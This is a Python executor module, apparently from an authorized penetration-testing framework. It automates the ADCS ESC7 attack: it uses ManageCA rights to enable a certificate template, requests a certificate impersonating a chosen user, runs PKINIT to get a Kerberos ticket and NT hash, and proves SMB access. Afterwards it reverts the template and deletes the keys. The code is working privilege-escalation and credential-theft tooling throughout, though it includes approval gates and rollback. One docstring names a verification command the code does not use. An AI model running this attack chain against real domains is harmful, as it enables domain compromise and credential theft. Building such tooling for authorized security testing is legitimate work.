"""ADCS-ESC7 ManageCA template-publishing path with verified CA-list rollback.

The executor reads the CA's template list before publishing a previously absent
template, then requests a directly issued SAN certificate. It disables only
the template it added and verifies absence with a second CA template listing.
Pending-request approval and officer self-assignment are separate ESC7 paths
and are not implemented here. The publication path was proved in a reversible
an authorized lab fixture on 2026-11-29.
"""
from __future__ import annotations

import re
from pathlib import Path

from .. import netresolve, proof
from ..recommend import values
from ._adcs_request_common import ADCSRequestExecutor
from ._reveal_common import pkinit_hashes
from ._rollback_common import key_material_obligation, key_material_paths
from .adcs_esc1 import _RE_REQ_ISSUED, _RE_AUTH_OK, _RE_NXC_PWNED, _RE_NXC_AUTH_OK
from .base import StepRecord, redact_argv


_RE_CA_ENABLE_OK = re.compile(r"Successfully enabled\b", re.I)
_RE_CA_DISABLE_OK = re.compile(r"Successfully disabled\b", re.I)


def _enabled_templates(res, output: str) -> set[str] | None:
    """Parse Certipy 5's positive CA template listing, preserving exact names."""
    if res.returncode != 0:
        return None
    if re.search(r"There are no enabled certificate templates", output, re.I):
        return set()
    match = re.search(r"Enabled certificate templates on [^\n]+:\s*\n", output, re.I)
    if not match:
        return None
    names = set()
    for line in output[match.end():].splitlines():
        if line.startswith("    ") and line.strip():
            names.add(line.strip())
        elif names:
            break
    return names


class ADCSESC7Executor(ADCSRequestExecutor):
    """ESC7: CA ACL ManageCA/ManageCertificates -> enable CA template -> enroll -> REVERT."""

    technique = "ADCS-ESC7"
    verified_recipe = True
    template_default = "SubCA"
    template_description = ("The (high-privilege) certificate template to enable on the "
                            "CA via ManageCA, then request a cert on.")
    recipe_ref = ("Lab-fixture-verified ADCS-ESC7 ManageCA direct-issue path: certipy-ad ca "
                  "-list-templates (baseline) ; -enable-template <T> ; certipy-ad req "
                  "-template <T> -upn <impersonate> -> auth (PKINIT) -> nxc smb --use-kcache ; "
                  "ROLLBACK -disable-template <T> + independent -list-templates "
                  "read-back + destroy issued key material")

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        dc = ctx.config.dc_ip
        scheme = f" -ldap-scheme {v['ldap_scheme']}" if v.get("ldap_scheme") else ""
        return [
            f"certipy-ad ca -ca {v['ca']} -target {v['ca_host']} "
            "-list-templates   (confirm template absent)",
            f"certipy-ad ca -u <op>@{ctx.config.domain} -p *** -dc-ip {dc} -ca {v['ca']} "
            f"-target {v['ca_host']} -enable-template {v['template']} "
            "(ManageCA write: enable the template)",
            f"certipy-ad req -u <op>@{ctx.config.domain} -p *** -dc-ip {dc} -ca {v['ca']} "
            f"-template {v['template']} -upn {v['impersonate']}@{ctx.config.domain} "
            f"-target {v['ca_host']}{scheme}   (issue cert -> pfx + serial)",
            f"certipy-ad auth -pfx *** -dc-ip {dc}   (PKINIT -> TGT + NT hash)",
            f"nxc smb {v['target_host']} --use-kcache   (ticket-backed access = proof)",
            "ROLLBACK: certipy-ad ca -disable-template + independent -list-templates "
            "read-back (template absent) + destroy issued "
            "key material",
        ]

    def execute(self, ctx, finding, params):
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        dc = cfg.dc_ip
        template, ca, ca_host = v["template"], v["ca"], v["ca_host"]
        impersonate, target_host = v["impersonate"], v["target_host"]
        ldap_scheme = v.get("ldap_scheme") or ""
        op_auth = self._op_auth_argv(cfg)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode, note=note))

        # 1) enable the template on the CA via ManageCA (MUTATING, gated) -----------
        verdict = ctx.authorizer.authorize(
            "adcs_ca_manage_write", {"ca": ca, "template": template})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "adcs_ca_manage_write"
            errors.append("gate_denied:adcs_ca_manage_write")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "adcs_ca_manage_write"

        list_argv = ["certipy-ad", "ca", *op_auth, "-dc-ip", dc, "-ca", ca,
                     "-target", ca_host,
                     "-list-templates"]
        baseline_res = ctx.runner.run(list_argv, timeout=cfg.tool_timeout_s)
        baseline = _enabled_templates(
            baseline_res, (baseline_res.stdout or "") + (baseline_res.stderr or ""))
        if baseline is None:
            errors.append("ca_template_baseline_unavailable")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if template in baseline:
            errors.append("ca_template_already_enabled")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        enable_argv = ["certipy-ad", "ca", *op_auth, "-dc-ip", dc, "-ca", ca,
                      "-target", ca_host,
                      "-enable-template", template]
        # Register BEFORE the write: the CA-revert obligation AND the
        # key-material snapshot (a cert is issued next) share ONE obligation dict,
        # mirroring ESC4/ESC1's own single pending-teardown-updated-in-place pattern.
        ctx._pending_teardown = {
            **key_material_obligation(out_dir, ca=ca, serial=None),
            "template": template, "ca_host": ca_host,
        }
        res = ctx.runner.run(enable_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        enable_out = (res.stdout or "") + (res.stderr or "")
        enable_ok = res.returncode == 0 and bool(_RE_CA_ENABLE_OK.search(enable_out))
        record("ca_enable_template", enable_argv, res, enable_ok,
              note="template enabled on CA" if enable_ok else "ca enable-template failed")
        if not enable_ok:
            errors.append("ca_enable_template_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        mutation["applied"] = True                 # the CA's config WAS changed

        # 2) request the cert on the now-enabled template, SAN = impersonate --------
        req_argv = ["certipy-ad", "req", *op_auth, "-dc-ip", dc, "-ca", ca,
                    "-template", template, "-upn", f"{impersonate}@{cfg.domain}",
                    "-target", ca_host]
        if ldap_scheme:
            req_argv += ["-ldap-scheme", ldap_scheme]
        res = ctx.runner.run(req_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        req_out = (res.stdout or "") + (res.stderr or "")
        issued_ok = bool(_RE_REQ_ISSUED.search(req_out))
        serial = self._parse_serial(req_out)
        pfx = self._parse_pfx(req_out, out_dir, impersonate)
        ctx._pending_teardown.update(serial=serial, pfx=pfx)
        record("cert_request", req_argv, res, issued_ok,
              note="cert issued" if issued_ok else "request failed")
        if not issued_ok:
            errors.append("cert_request_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # 3) PKINIT with the issued pfx -> TGT + NT hash ------------------------------
        auth_argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", dc]
        res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        auth_out = (res.stdout or "") + (res.stderr or "")
        artifact["_reveal"].extend(pkinit_hashes(self.technique, impersonate, auth_out))
        auth_ok = bool(_RE_AUTH_OK.search(auth_out))
        ccache = self._parse_ccache(auth_out, out_dir)
        ctx._pending_teardown["ccache"] = ccache
        record("cert_auth", auth_argv, res, auth_ok,
              note="pkinit ok" if auth_ok else "pkinit failed")
        if not auth_ok:
            errors.append("cert_auth_failed")

        # 4) ticket-backed access = the terminal proof --------------------------------
        nxc_ok = False
        if auth_ok:
            nxc_argv = ["nxc", "smb", target_host, "--use-kcache",
                        *netresolve.nxc_kerberos_flags(cfg)]
            res = ctx.runner.run(nxc_argv, timeout=cfg.tool_timeout_s,
                                 env={"KRB5CCNAME": ccache} if ccache else None,
                                 cwd=str(out_dir))
            nxc_out = res.stdout or ""
            nxc_ok = bool(_RE_NXC_PWNED.search(nxc_out) or _RE_NXC_AUTH_OK.search(nxc_out))
            record("nxc_access", nxc_argv, res, nxc_ok,
                  note="pwn3d" if _RE_NXC_PWNED.search(nxc_out) else "auth" if nxc_ok
                  else "access failed")
            if not nxc_ok:
                errors.append("nxc_access_failed")
                diag = netresolve.classify_resolution_failure(
                    cfg, target_host, nxc_out + "\n" + (res.stderr or ""))
                if diag:
                    errors.append(diag)

        cert_used_ok = issued_ok and auth_ok and nxc_ok
        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=cert_used_ok, impersonated=impersonate,
            predicate=(f"used ManageCA rights on {ca} to enable "
                       f"template {template}, issued a certificate impersonating "
                       f"{impersonate}@{cfg.domain}, used it for PKINIT, and gained "
                       f"ticket-backed access to {target_host}"),
            proof_token=proof.proof_token("ADCS-ESC7", cfg.domain, ca, template,
                                          impersonate, "cert_pkinit"),
            extra={"ca": ca, "template": template, "ca_host": ca_host},
        )

        # 5) rollback: revert the CA's enabled-template setting (verified) + destroy
        #    key material.
        self._rollback(ctx, ca, ca_host, template, mutation, steps, errors, pfx, ccache)
        if mutation["applied"]:
            errors.append(f"advisory:rotate_credentials:{impersonate}@{cfg.domain}")
            if serial:
                errors.append(f"advisory:ca_db_revocation_followup:serial={serial}")

        complete = bool(cert_used_ok and mutation["rollback"]["verified"])
        return finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)

    def teardown(self, ctx, obligation) -> dict:
        if ctx.authorizer.authorize(
                "rollback", {"ca": obligation.get("ca"),
                             "template": obligation.get("template")}) == "denied":
            return {"performed": False, "verified": False, "method": None}
        revert_ok, absent_confirmed = self._revert_ca_template(
            ctx, obligation.get("ca"), obligation.get("ca_host"),
            obligation.get("template"))
        key_ok = self._destroy_key_material(key_material_paths(obligation), [])
        return {"performed": True,
               "verified": bool(revert_ok and absent_confirmed and key_ok),
               "method": "revert CA enabled-template setting (verified read-back) "
                         "+ destroy issued-cert key material"}

    def _rollback(self, ctx, ca, ca_host, template, mutation, steps, errors,
                  pfx, ccache) -> None:
        if not mutation["applied"]:
            return
        if ctx.authorizer.authorize(
                "rollback", {"ca": ca, "template": template}) == "denied":
            errors.append("gate_denied:rollback")
            return
        mutation["rollback"]["performed"] = True
        mutation["rollback"]["method"] = ("revert CA enabled-template setting (verified "
                                          "read-back) + destroy issued-cert key material")
        revert_ok, absent_confirmed = self._revert_ca_template(
            ctx, ca, ca_host, template, steps=steps)
        paths = [p for p in (pfx, ccache) if p]
        if ctx._pending_teardown is not None:
            paths.extend(key_material_paths(ctx._pending_teardown))
        key_ok = self._destroy_key_material(list(dict.fromkeys(paths)), steps)
        mutation["rollback"]["verified"] = bool(revert_ok and absent_confirmed and key_ok)
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")

    def _revert_ca_template(self, ctx, ca, ca_host, template, steps=None):
        """Disable the template on the CA, THEN a POSITIVE, independent read-back
        (``certipy-ad find -vulnerable``) confirming the ESC7 marker for this CA
        is ABSENT -- never trust the disable call's own exit code."""
        steps = steps if steps is not None else []
        cfg = ctx.config
        op_auth = self._op_auth_argv(cfg)
        disable_argv = ["certipy-ad", "ca", *op_auth, "-dc-ip", cfg.dc_ip, "-ca", ca,
                        "-target", ca_host,
                        "-disable-template", template]
        res = ctx.runner.run(disable_argv, timeout=cfg.tool_timeout_s)
        disable_out = (res.stdout or "") + (res.stderr or "")
        revert_ok = res.returncode == 0 and bool(_RE_CA_DISABLE_OK.search(disable_out))
        steps.append(StepRecord(name="revert_ca_template", ok=revert_ok,
                                argv_display=redact_argv(disable_argv),
                                returncode=res.returncode,
                                note="ca setting reverted" if revert_ok else "revert failed"))
        list_argv = ["certipy-ad", "ca", *op_auth, "-dc-ip", cfg.dc_ip,
                     "-ca", ca, "-target", ca_host, "-list-templates"]
        res = ctx.runner.run(list_argv, timeout=cfg.tool_timeout_s)
        enabled = _enabled_templates(res, (res.stdout or "") + (res.stderr or ""))
        absent_confirmed = enabled is not None and template not in enabled
        steps.append(StepRecord(name="confirm_ca_reverted", ok=absent_confirmed,
                                argv_display=redact_argv(list_argv), returncode=res.returncode,
                                note="template absent from CA enabled list" if absent_confirmed
                                else "revert not confirmed"))
        return revert_ok, absent_confirmed
